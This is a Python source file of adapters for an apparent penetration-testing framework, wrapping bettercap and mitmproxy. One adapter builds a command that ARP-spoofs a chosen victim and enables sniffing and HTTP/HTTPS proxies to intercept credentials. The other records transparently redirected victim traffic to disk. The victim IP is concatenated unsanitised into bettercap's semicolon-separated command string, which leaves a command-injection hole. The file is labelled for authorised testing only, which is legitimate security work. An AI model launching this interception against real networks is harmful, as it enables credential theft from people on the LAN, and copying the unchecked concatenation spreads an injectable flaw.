"""MITM adapters for zedx: bettercap full MITM and mitmproxy transparent capture."""
from core.base import Adapter, Param, Command
import os

DATA = os.environ.get("ZEDX_DATA", "/data")


class BettercapMITM(Adapter):
    key = "mitm.bettercap"
    name = "Bettercap Full MITM"
    category = "MITM"
    tool = "bettercap"
    description = ("ARP-spoof the target then sniff traffic with transparent HTTP/HTTPS "
                   "proxies for credential and content interception on the LAN "
                   "(authorized targets only)")
    needs_interface = False
    needs_monitor = False
    needs_root = True
    dangerous = True

    def params(self):
        return [
            Param("iface_lan", "LAN interface", default="eth0",
                  placeholder="eth0",
                  help="Wired or managed wlan on the target LAN (not a monitor iface)"),
            Param("target", "Target IP", required=True,
                  placeholder="192.168.1.50",
                  help="Victim host to ARP-spoof; comma-separate for several"),
        ]

    def build(self, p, iface):
        lan = p.get("iface_lan") or "eth0"
        target = self._req(p, "target")
        eval_str = ("set arp.spoof.targets " + target + "; "
                    "arp.spoof on; net.sniff on; http.proxy on; https.proxy on")
        argv = ["bettercap", "-iface", lan, "-eval", eval_str]
        return Command(argv=argv, needs_root=True)


class MitmproxyTransparent(Adapter):
    key = "mitm.mitmproxy"
    name = "Mitmproxy Transparent Capture"
    category = "MITM"
    tool = "mitmdump"
    description = ("Run mitmdump in transparent mode and record flows to disk. You must set "
                   "up the iptables REDIRECT rules (redirect victim 80/443 to mitmproxy's "
                   "port) and ARP-poison the victim separately before starting this "
                   "(authorized targets only)")
    needs_interface = False
    needs_monitor = False
    needs_root = True
    dangerous = True

    def params(self):
        return [
            Param("listen_port", "Listen port", "number", default="8080",
                  placeholder="8080",
                  help="Port the iptables REDIRECT rule points victim traffic at"),
        ]

    def build(self, p, iface):
        out = os.path.join(DATA, "mitm.flows")
        port = str(p.get("listen_port") or "8080")
        argv = ["mitmdump", "--mode", "transparent",
                "--listen-port", port, "-w", out]
        return Command(argv=argv, needs_root=True, artifact=out)
